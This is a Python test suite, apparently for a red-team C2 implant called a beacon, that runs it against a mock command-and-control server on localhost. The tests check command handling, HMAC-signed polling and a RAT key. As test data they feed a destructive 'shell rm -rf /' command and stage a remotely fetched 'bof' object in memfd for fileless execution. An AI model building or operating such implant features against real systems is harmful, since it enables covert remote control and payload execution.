"""Native C beacon end-to-end against the C mock lazyc2 server."""

import os
import socket
import subprocess
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
BEACON = ROOT / "build" / "bin" / "ww_beacon"
MOCK = ROOT / "build" / "bin" / "ww_mock_c2"


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


def _server(port: int, key_hex: str, *extra: str):
    proc = subprocess.Popen(
        [str(MOCK), "--port", str(port), "--key", key_hex, *extra],
        stdout=subprocess.PIPE,
        stderr=subprocess.DEVNULL,
        text=True,
    )
    line = proc.stdout.readline()
    if not line.startswith("PORT "):
        proc.kill()
        raise RuntimeError(f"mock c2 did not announce a port: {line!r}")
    return proc


@unittest.skipUnless(BEACON.exists() and MOCK.exists(), "native beacon not built (make)")
class NativeBeaconTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="ww-native-beacon-"))
        self.key = os.urandom(32)
        self.keyfile = self.tmp / "key.aes"
        self.keyfile.write_bytes(self.key)
        self.key_hex = self.key.hex()

    def _beacon(self, port: int, *extra: str, rat_key: str | None = None):
        env = dict(os.environ)
        env.pop("WW_LAZYC2_RAT_KEY", None)
        cmd = [
            str(BEACON),
            "--c2",
            f"http://127.0.0.1:{port}",
            "--client-id",
            "ww-native",
            "--key",
            str(self.keyfile),
            "--sleep",
            "0",
            *extra,
        ]
        if rat_key:
            cmd += ["--rat-key", rat_key]
        return subprocess.run(cmd, capture_output=True, text=True, timeout=120, env=env)

    def test_exit_command_reports_to_mock(self):
        port = _free_port()
        server = _server(port, self.key_hex, "--command", "exit")
        try:
            proc = self._beacon(port)
            self.assertIn("ok=True", proc.stdout)
            server.kill()
            log = server.stdout.read()
        finally:
            server.wait(timeout=5)
        self.assertIn('"command":"exit"', log)
        self.assertIn('"status":"ok"', log)

    def test_unknown_command_is_rejected(self):
        port = _free_port()
        server = _server(port, self.key_hex, "--command", "shell rm -rf /", "--command", "exit")
        try:
            proc = self._beacon(port)
            self.assertIn("ok=False", proc.stdout)
            self.assertIn("unknown command", proc.stdout)
        finally:
            server.kill()
            server.wait(timeout=5)

    def test_hmac_signed_poll(self):
        port = _free_port()
        server = _server(port, self.key_hex, "--rat-key", "sekret", "--command", "exit")
        try:
            proc = self._beacon(port, rat_key="sekret")
            self.assertIn("ok=True", proc.stdout)
        finally:
            server.kill()
            server.wait(timeout=5)

    def test_wrong_rat_key_is_visible(self):
        port = _free_port()
        server = _server(port, self.key_hex, "--rat-key", "sekret")
        try:
            proc = self._beacon(port, "--once", rat_key="wrong")
            self.assertIn("403", proc.stdout)
        finally:
            server.kill()
            server.wait(timeout=5)

    def test_remote_payload_staged_in_memfd(self):
        port = _free_port()
        server = _server(
            port,
            self.key_hex,
            "--command",
            f"bof http://127.0.0.1:{port}/bof.o",
            "--command",
            "exit",
        )
        try:
            proc = self._beacon(port)
            self.assertIn("/proc/self/fd/", proc.stdout)
        finally:
            server.kill()
            server.wait(timeout=5)
            server.stdout.close()


if __name__ == "__main__":
    unittest.main()
